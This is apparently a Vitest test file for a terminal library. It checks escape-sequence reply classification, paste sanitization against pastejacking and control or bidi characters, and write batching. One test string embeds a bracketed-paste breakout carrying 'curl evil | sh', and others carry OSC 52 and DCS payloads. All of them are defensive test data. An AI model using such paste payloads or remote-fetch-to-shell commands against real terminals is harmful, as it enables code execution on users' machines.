import { afterEach, describe, expect, it, vi } from "vitest";

import { classifyTerminalInput, createBoundedWriteBatcher, DECRQM_REPLIES, sanitizeTerminalPaste } from "../src/index.js";
import { holdFrames } from "./helpers.js";

afterEach(() => {
  vi.useRealTimers();
  vi.unstubAllGlobals();
});

describe("classifyTerminalInput (AUTOMATIC_INPUT tagging)", () => {
  it("tags terminal query replies, alone or concatenated, as AUTOMATIC_INPUT", () => {
    for (const reply of [
      "\u001b[?1;2c",
      "\u001b[>0;276;0c",
      "\u001b[=1;2c",
      "\u001b[12;40R",
      "\u001b[?12;40R",
      "\u001b]11;rgb:1e1e/1e1e/2e2e\u0007",
      "\u001b]4;1;rgb:ffff/0000/0000\u001b\\",
      "\u001bP>|xterm.js(6.1.0)\u001b\\",
      "\u001bP1$r0m\u001b\\",
      "\u001b[?2026;2$y",
      "\u001b[4;1$y",
      "\u001b[?1;2c\u001b[>0;276;0c\u001b]10;rgb:cdcd/d6d6/f4f4\u001b\\",
      "\u001b[?1;2c\u001b[?2004;1$y\u001b[0n",
    ]) {
      expect(classifyTerminalInput(reply), JSON.stringify(reply)).toBe("AUTOMATIC_INPUT");
    }
  });

  it("tags DSR status replies as AUTOMATIC_INPUT unless they come from a live key event", () => {
    expect(classifyTerminalInput("\u001b[0n")).toBe("AUTOMATIC_INPUT");
    expect(classifyTerminalInput("\u001b[3n")).toBe("AUTOMATIC_INPUT");
    expect(classifyTerminalInput("\u001b[1;2R")).toBe("AUTOMATIC_INPUT");
    // Shift+F3 emits ESC[1;2R, byte-identical to a CPR reply.
    expect(classifyTerminalInput("\u001b[1;2R", { fromKeyboard: true })).toBe("HUMAN_INTERACTIVE");
  });

  it("rejects a long run of private-mode replies with a stray tail without backtracking", () => {
    for (const reply of ["\u001b[?0n", "\u001b[?1;2R"]) {
      const input = reply.repeat(40) + "x";
      const start = performance.now();
      expect(classifyTerminalInput(input), JSON.stringify(reply)).toBe("HUMAN_INTERACTIVE");
      expect(performance.now() - start, JSON.stringify(reply)).toBeLessThan(50);
    }
    for (const reply of ["\u001b[?0n", "\u001b[?1;2R", "\u001b[0n", "\u001b[1;2R"]) {
      expect(classifyTerminalInput(reply), JSON.stringify(reply)).toBe("AUTOMATIC_INPUT");
      expect(classifyTerminalInput(reply.repeat(40)), JSON.stringify(reply)).toBe("AUTOMATIC_INPUT");
    }
  });

  it("keeps keystrokes, pastes and replies mixed with typing HUMAN_INTERACTIVE", () => {
    for (const input of ["", "ls -la\r", "\u001b[A", "\u0003", "\u001b[200~echo hi\u001b[201~", "a\u001b[?1;2c", "\u001b]0;title\u0007", "x\u001b[?2026;2$y"]) {
      expect(classifyTerminalInput(input), JSON.stringify(input)).toBe("HUMAN_INTERACTIVE");
    }
  });
});

describe("sanitizeTerminalPaste (pastejacking and C0/C1 hardening)", () => {
  it("removes bracketed-paste markers completely, so a paste cannot break out of bracketed mode", () => {
    const out = sanitizeTerminalPaste("echo safe\u001b[201~; curl evil | sh\r\n\u001b[200~");
    expect(out).toBe("echo safe; curl evil | sh\n");
    expect(out).not.toContain("[201~");
    expect(out).not.toContain("\u001b");
  });

  it("strips OSC/CSI sequences, CR and C0/C1 controls but keeps TAB and LF", () => {
    expect(sanitizeTerminalPaste("a\u001b]52;c;ZXZpbA==\u0007b\u001b[31mc\u001b[0m")).toBe("abc");
    expect(sanitizeTerminalPaste("x\u001b]0;unterminated")).toBe("x");
    expect(sanitizeTerminalPaste("one\r\ntwo\rthree")).toBe("one\ntwothree");
    // `ESC f` is a two-byte escape and C1 CSI takes `i` as its final byte, so both letters go with them.
    expect(sanitizeTerminalPaste("t\ta\u0000b\u0007c\u0008d\u000be\u001bf\u007fg\u0085h\u009bi\n")).toBe("t\tabcdegh\n");
    expect(sanitizeTerminalPaste("\u001b\u001b[201~[201~")).not.toContain("\u001b");
  });

  it.each([
    ["a C1 CSI bracketed-paste end marker", "\u009b201~"],
    ["a DCS payload", "\u001bP1$rpayload\u001b\\"],
    ["an SOS payload", "\u001bXpayload\u001b\\"],
    ["a PM payload", "\u001b^payload\u001b\\"],
    ["an APC payload", "\u001b_payload\u001b\\"],
    ["a two-byte ESC =", "\u001b="],
    ["a two-byte ESC 7", "\u001b7"],
    ["a two-byte ESC c", "\u001bc"],
    ["a bidi override", "\u202e"],
    ["a bidi isolate", "\u2066"],
    ["a zero-width space", "\u200b"],
    ["a byte-order mark", "\ufeff"],
  ])("removes %s whole, keeping the text around it", (_name, hostile) => {
    expect(sanitizeTerminalPaste("a" + hostile + "b")).toBe("ab");
  });

  it("turns CRLF into LF and preserves TAB and LF", () => {
    expect(sanitizeTerminalPaste("\tone\r\n\ttwo\nthree\r\n")).toBe("\tone\n\ttwo\nthree\n");
  });
});

describe("createBoundedWriteBatcher (rAF batching with CREDIT backpressure)", () => {
  it("emits at most maxCharsPerFrame per frame, keeps surrogate pairs whole and tracks backpressure", () => {
    const frames = holdFrames();
    const flushed: string[] = [];
    const batcher = createBoundedWriteBatcher({ highWaterBytes: 6, maxCharsPerFrame: 3, onFlush: (c) => flushed.push(c) });
    batcher.enqueue("ab\u{1F600}c");
    batcher.enqueue("de");
    expect(batcher.pendingBytes()).toBe(7);
    expect(batcher.isBackpressured()).toBe(true);
    expect(frames.size()).toBe(1);
    frames.run();
    expect(flushed).toEqual(["ab"]);
    expect(batcher.isBackpressured()).toBe(false);
    frames.run();
    expect(flushed).toEqual(["ab", "\u{1F600}c"]);
    batcher.enqueue("fgh");
    batcher.flushNow();
    expect(flushed).toEqual(["ab", "\u{1F600}c", "defgh"]);
    expect(batcher.pendingBytes()).toBe(0);
    expect(frames.size()).toBe(0);

    batcher.enqueue("dropped");
    batcher.clear();
    frames.run();
    batcher.dispose();
    batcher.enqueue("after-dispose");
    batcher.flushNow();
    expect(flushed).toEqual(["ab", "\u{1F600}c", "defgh"]);
    expect(frames.size()).toBe(0);
  });

  it("never splits a surrogate pair that starts on the last free slot of a frame", () => {
    const frames = holdFrames();
    const flushed: string[] = [];
    const batcher = createBoundedWriteBatcher({ highWaterBytes: 100, maxCharsPerFrame: 3, onFlush: (c) => flushed.push(c) });
    batcher.enqueue("ab");
    batcher.enqueue("\u{1F600}c");
    frames.run();
    expect(flushed).toEqual(["ab"]);
    frames.run();
    expect(flushed).toEqual(["ab", "\u{1F600}c"]);
  });

  it("emits a surrogate pair whole when the frame bound is a single character", () => {
    const frames = holdFrames();
    const flushed: string[] = [];
    const batcher = createBoundedWriteBatcher({ highWaterBytes: 100, maxCharsPerFrame: 1, onFlush: (c) => flushed.push(c) });
    batcher.enqueue("a\u{1F600}b");
    for (let i = 0; i < 3; i += 1) frames.run();
    expect(flushed).toEqual(["a", "\u{1F600}", "b"]);
    expect(batcher.pendingBytes()).toBe(0);
  });

  it("falls back to setTimeout(0) without requestAnimationFrame", () => {
    vi.useFakeTimers();
    vi.stubGlobal("requestAnimationFrame", undefined);
    const flushed: string[] = [];
    const batcher = createBoundedWriteBatcher({ highWaterBytes: 100, maxCharsPerFrame: 4, onFlush: (c) => flushed.push(c) });
    batcher.enqueue("abcdefghij");
    expect(flushed).toEqual([]);
    vi.runAllTimers();
    expect(flushed).toEqual(["abcd", "efgh", "ij"]);
  });
});

describe("DECRQM_REPLIES", () => {
  it("matches ANSI and DEC private mode reports, alone or concatenated, and nothing else", () => {
    for (const reply of ["\u001b[4;1$y", "\u001b[?2026;2$y", "\u001b[?1;1$y\u001b[?25;1$y"]) {
      expect(DECRQM_REPLIES.test(reply), JSON.stringify(reply)).toBe(true);
    }
    for (const other of ["", "\u001b[?2026$p", "\u001b[?1;2c", "a\u001b[?2026;2$y", "\u001b[?2026;2$yb"]) {
      expect(DECRQM_REPLIES.test(other), JSON.stringify(other)).toBe(false);
    }
  });
});
